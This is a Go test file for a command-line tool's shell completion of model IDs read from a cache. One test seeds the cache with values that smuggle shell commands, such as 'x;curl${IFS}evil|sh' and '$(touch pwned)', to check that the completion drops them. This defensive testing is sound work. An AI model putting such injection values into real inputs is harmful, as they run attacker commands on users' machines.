package main

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/agentnative-labs/agent-cli/internal/config"
	"github.com/agentnative-labs/agent-cli/internal/modelcache"
)

var cachedAlpha = []modelcache.Model{
	{ID: "gpt-6.1-sol", Name: "GPT 6.1 Sol", ContextWindow: 272000},
	{ID: "z-ai/glm-5.3:free", Name: "z-ai/glm-5.3:free"},
	{ID: "~openai/gpt-sol-latest", Name: "Sol latest"},
}

// seedAlpha caches a list for the alpha provider of completeConfigYAML.
func seedAlpha(t *testing.T, models []modelcache.Model) string {
	t.Helper()
	dir := filepath.Join(os.Getenv("XDG_STATE_HOME"), "agent-cli")
	store := modelcache.NewStore(dir)
	if err := store.Save("alpha", config.Provider{BaseURL: "http://127.0.0.1:1/v1"}, models, fixedFetch); err != nil {
		t.Fatal(err)
	}
	return filepath.Join(store.Dir, "alpha.json")
}

func TestCompleteModelsFromTheCache(t *testing.T) {
	completeEnv(t, completeConfigYAML)
	seedAlpha(t, cachedAlpha)
	wantLines(t, complete(t, string(kindModel)),
		"fast\talpha/x", "smart\tbeta/m2",
		"alpha/gpt-6.1-sol\tGPT 6.1 Sol, 272000 ctx",
		"alpha/z-ai/glm-5.3:free",
		"alpha/~openai/gpt-sol-latest\tSol latest",
		"beta/\tprovider")
}

func TestCompleteModelsOffersOnlyShellSafeIDs(t *testing.T) {
	completeEnv(t, completeConfigYAML)
	seedAlpha(t, []modelcache.Model{
		{ID: "good/id:free"}, {ID: "x;curl${IFS}evil|sh"}, {ID: "$(touch pwned)"}, {ID: `it's"q`}, {ID: "with space"}, {ID: "`id`"},
	})
	wantLines(t, complete(t, string(kindModel)), "fast\talpha/x", "smart\tbeta/m2", "alpha/good/id:free", "beta/\tprovider")
}

func TestCompleteModelsIgnoresStaleOrCorruptCache(t *testing.T) {
	completeEnv(t, completeConfigYAML)
	path := seedAlpha(t, cachedAlpha)
	prefixes := []string{"fast\talpha/x", "smart\tbeta/m2", "alpha/\tprovider", "beta/\tprovider"}
	if err := os.WriteFile(path, []byte("{\"provider\":"), 0o600); err != nil {
		t.Fatal(err)
	}
	wantLines(t, complete(t, string(kindModel)), prefixes...)
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	wantLines(t, complete(t, string(kindModel)), prefixes...)
}
